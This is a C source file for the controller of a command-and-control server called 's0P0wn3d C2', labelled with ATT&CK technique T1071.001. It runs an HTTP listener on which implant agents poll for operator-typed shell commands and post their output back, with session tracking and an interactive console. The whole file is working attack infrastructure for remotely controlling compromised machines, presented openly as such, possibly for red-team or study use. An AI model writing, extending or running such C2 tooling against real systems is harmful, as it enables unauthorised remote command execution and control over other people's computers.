/*
 * controller/main.c — s0P0wn3d C2 Server (M1)
 *
 * HTTP server on port 8080 with session management.
 *
 * CLI commands:
 *   <cmd>          → queue a shell command for the first active session
 *   <session> <cmd> → target a specific session
 *   sessions       → list all active sessions
 *   shell_stop     → stop the persistent shell
 *   info           → get system info from the agent
 *   quit           → exit
 *
 * ATT&CK: T1071.001 (Web Protocols)
 */

#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>

#ifdef _WIN32
  #include <winsock2.h>
  #include <ws2tcpip.h>
  #pragma comment(lib, "ws2_32.lib")
#else
  #include <sys/socket.h>
  #include <netinet/in.h>
  #include <arpa/inet.h>
  #include <unistd.h>
  #include <pthread.h>
#endif

#include "../shared/protocol.h"
#include "../shared/http.h"
#include "../shared/cJSON.h"
#include "session.h"

/* ── Command queue (per-session) ───────────────────────────────────── */

typedef struct {
    char cmd[MAX_CMD_LEN];
    char args[MAX_ARGS_LEN];
    int  seq;
} queued_cmd_t;

#define CMD_QUEUE_SIZE 16

static queued_cmd_t cmd_queue[CMD_QUEUE_SIZE];
static int cmd_head = 0;
static int cmd_tail = 0;
static int cmd_count = 0;

static void queue_command(const char *cmd, const char *args, int seq)
{
    if (cmd_count >= CMD_QUEUE_SIZE) {
        fprintf(stderr, "[controller] queue full, dropping\n");
        return;
    }
    strncpy(cmd_queue[cmd_head].cmd, cmd, MAX_CMD_LEN - 1);
    strncpy(cmd_queue[cmd_head].args, args ? args : "", MAX_ARGS_LEN - 1);
    cmd_queue[cmd_head].seq = seq;
    cmd_head = (cmd_head + 1) % CMD_QUEUE_SIZE;
    cmd_count++;
}

static int dequeue_command(queued_cmd_t *out)
{
    if (cmd_count == 0) return 0;
    *out = cmd_queue[cmd_tail];
    cmd_tail = (cmd_tail + 1) % CMD_QUEUE_SIZE;
    cmd_count--;
    return 1;
}

/* ── Request handler ───────────────────────────────────────────────── */

static void handle_request(int client_fd, const char *client_addr)
{
    char buf[16384];
    int n = recv(client_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return;
    buf[n] = '\0';

    http_request_t req;
    if (http_parse_request(buf, (size_t)n, &req) != 0) {
        char resp[512];
        size_t len = http_build_response(resp, sizeof(resp), 400,
                                         "text/plain", "Bad Request");
        send(client_fd, resp, len, 0);
        return;
    }

    char response_body[8192];
    int status = 200;

    if (strcmp(req.method, "GET") == 0 && strcmp(req.path, EP_PING) == 0) {
        /*
         * Return next queued command.
         * If queue is empty, send heartbeat (empty cmd).
         */
        queued_cmd_t qcmd;
        if (dequeue_command(&qcmd)) {
            cJSON *root = cJSON_CreateObject();
            cJSON_AddStringToObject(root, "cmd", qcmd.cmd);
            cJSON_AddStringToObject(root, "args", qcmd.args);
            cJSON_AddNumberToObject(root, "seq", qcmd.seq);
            char *str = cJSON_PrintUnformatted(root);
            snprintf(response_body, sizeof(response_body), "%s", str);
            free(str);
            cJSON_Delete(root);
            printf("[controller] %s → GET /ping (cmd: \"%s\" args: \"%s\" seq: %d)\n",
                   client_addr, qcmd.cmd, qcmd.args, qcmd.seq);
        } else {
            /* Heartbeat */
            snprintf(response_body, sizeof(response_body),
                     "{\"cmd\":\"\",\"args\":\"\",\"seq\":0}");
        }

    } else if (strcmp(req.method, "POST") == 0 && strcmp(req.path, EP_RESULT) == 0) {
        /* Parse and log the result */
        cJSON *root = cJSON_Parse(req.body);
        if (root) {
            cJSON *out_json  = cJSON_GetObjectItem(root, "output");
            cJSON *sess_json = cJSON_GetObjectItem(root, "session");
            cJSON *seq_json  = cJSON_GetObjectItem(root, "seq");

            const char *output  = cJSON_IsString(out_json) ? out_json->valuestring : "";
            const char *session = cJSON_IsString(sess_json) ? sess_json->valuestring : "unknown";
            int seq = cJSON_IsNumber(seq_json) ? (int)seq_json->valuedouble : 0;

            /* Update session state */
            session_touch(session);
            session_record(session, "(result)", output, seq);

            printf("[controller] %s → POST /result [session: %s, seq: %d]\n",
                   client_addr, session, seq);
            printf("  ┌─ output ─────────────────────────────────────\n");
            /* Print output with indentation */
            const char *p = output;
            while (*p) {
                const char *nl = strchr(p, '\n');
                size_t line_len = nl ? (size_t)(nl - p) : strlen(p);
                if (line_len > 120) line_len = 120;
                printf("  │ %.*s\n", (int)line_len, p);
                p = nl ? nl + 1 : p + line_len;
            }
            printf("  └──────────────────────────────────────────────\n");

            cJSON_Delete(root);
        }
        snprintf(response_body, sizeof(response_body), "{\"status\":\"ok\"}");

    } else {
        status = 404;
        snprintf(response_body, sizeof(response_body), "{\"error\":\"not found\"}");
    }

    char resp[16384];
    size_t len = http_build_response(resp, sizeof(resp), status,
                                     "application/json", response_body);
    send(client_fd, resp, len, 0);
}

/* ── Thread per connection (POSIX) ─────────────────────────────────── */

#ifndef _WIN32
static void *handle_client(void *arg)
{
    int fd = *(int *)arg;
    free(arg);

    char addr[INET_ADDRSTRLEN] = "?";
    struct sockaddr_in client_addr;
    socklen_t addr_len = sizeof(client_addr);
    if (getpeername(fd, (struct sockaddr *)&client_addr, &addr_len) == 0)
        inet_ntop(AF_INET, &client_addr.sin_addr, addr, sizeof(addr));

    handle_request(fd, addr);
    close(fd);
    return NULL;
}
#endif

/* ── CLI ───────────────────────────────────────────────────────────── */

static void print_help(void)
{
    printf("\n");
    printf("  Commands:\n");
    printf("    <cmd>              Queue shell command (first active session)\n");
    printf("    shell_stop         Stop the persistent shell\n");
    printf("    info               Get system info from agent\n");
    printf("    sessions           List active sessions\n");
    printf("    quit               Exit\n");
    printf("\n");
}

static int handle_cli_input(const char *line)
{
    if (strcmp(line, "quit") == 0 || strcmp(line, "exit") == 0)
        return 0;

    if (strcmp(line, "help") == 0 || strcmp(line, "?") == 0) {
        print_help();
        return 1;
    }

    if (strcmp(line, "sessions") == 0) {
        session_list();
        return 1;
    }

    if (strcmp(line, "shell_stop") == 0) {
        session_t *s = session_first_active();
        if (s) {
            int seq = session_next_seq(s->id);
            queue_command(CMD_SHELL_STOP, "", seq);
            printf("[controller] queued: shell_stop → %s (seq %d)\n", s->id, seq);
        } else {
            printf("[controller] no active session\n");
        }
        return 1;
    }

    if (strcmp(line, "info") == 0) {
        session_t *s = session_first_active();
        if (s) {
            int seq = session_next_seq(s->id);
            queue_command(CMD_INFO, "", seq);
            printf("[controller] queued: info → %s (seq %d)\n", s->id, seq);
        } else {
            printf("[controller] no active session\n");
        }
        return 1;
    }

    /* Default: shell command */
    session_t *s = session_first_active();
    if (s) {
        int seq = session_next_seq(s->id);
        queue_command(CMD_SHELL, line, seq);
        printf("[controller] queued: shell \"%s\" → %s (seq %d)\n", line, s->id, seq);
    } else {
        queue_command(CMD_SHELL, line, 1);
        printf("[controller] queued: shell \"%s\" (no session yet)\n", line);
    }
    return 1;
}

/* ── Main ──────────────────────────────────────────────────────────── */

int main(void)
{
#ifdef _WIN32
    WSADATA wsa;
    WSAStartup(MAKEWORD(2, 2), &wsa);
#endif

    session_init();

    /* Create listening socket */
    int server_fd = socket(AF_INET, SOCK_STREAM, 0);
    if (server_fd < 0) {
        perror("[controller] socket");
        return 1;
    }

    int opt = 1;
    setsockopt(server_fd, SOL_SOCKET, SO_REUSEADDR, (const char *)&opt, sizeof(opt));

    struct sockaddr_in addr;
    memset(&addr, 0, sizeof(addr));
    addr.sin_family = AF_INET;
    addr.sin_addr.s_addr = INADDR_ANY;
    addr.sin_port = htons(C2_PORT);

    if (bind(server_fd, (struct sockaddr *)&addr, sizeof(addr)) != 0) {
        perror("[controller] bind");
        return 1;
    }

    if (listen(server_fd, 5) != 0) {
        perror("[controller] listen");
        return 1;
    }

    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║   s0P0wn3d C2 Controller — M1 (Remote Shell)   ║\n");
    printf("╚══════════════════════════════════════════════════╝\n");
    printf("[controller] listening on 0.0.0.0:%d\n", C2_PORT);
    printf("[controller] type 'help' for commands\n\n");

    char line[MAX_CMD_LEN + MAX_ARGS_LEN];
    int running = 1;

    while (running) {
#ifdef _WIN32
        DWORD timeout = 1000;
        setsockopt(server_fd, SOL_SOCKET, SO_RCVTIMEO, (const char *)&timeout, sizeof(timeout));
#else
        struct timeval tv = { 1, 0 };
        setsockopt(server_fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
#endif

        if (fgets(line, sizeof(line), stdin)) {
            line[strcspn(line, "\r\n")] = '\0';
            if (line[0] != '\0')
                running = handle_cli_input(line);
        }

        /* Accept connections */
        struct sockaddr_in client_addr;
        socklen_t client_len = sizeof(client_addr);
        int client_fd = accept(server_fd, (struct sockaddr *)&client_addr, &client_len);

        if (client_fd >= 0) {
            char addr_str[INET_ADDRSTRLEN];
            inet_ntop(AF_INET, &client_addr.sin_addr, addr_str, sizeof(addr_str));

#ifdef _WIN32
            handle_request(client_fd, addr_str);
            closesocket(client_fd);
#else
            int *fd_ptr = malloc(sizeof(int));
            *fd_ptr = client_fd;
            pthread_t thread;
            pthread_create(&thread, NULL, handle_client, fd_ptr);
            pthread_detach(thread);
#endif
        }
    }

#ifdef _WIN32
    closesocket(server_fd);
    WSACleanup();
#else
    close(server_fd);
#endif

    printf("[controller] shutting down.\n");
    return 0;
}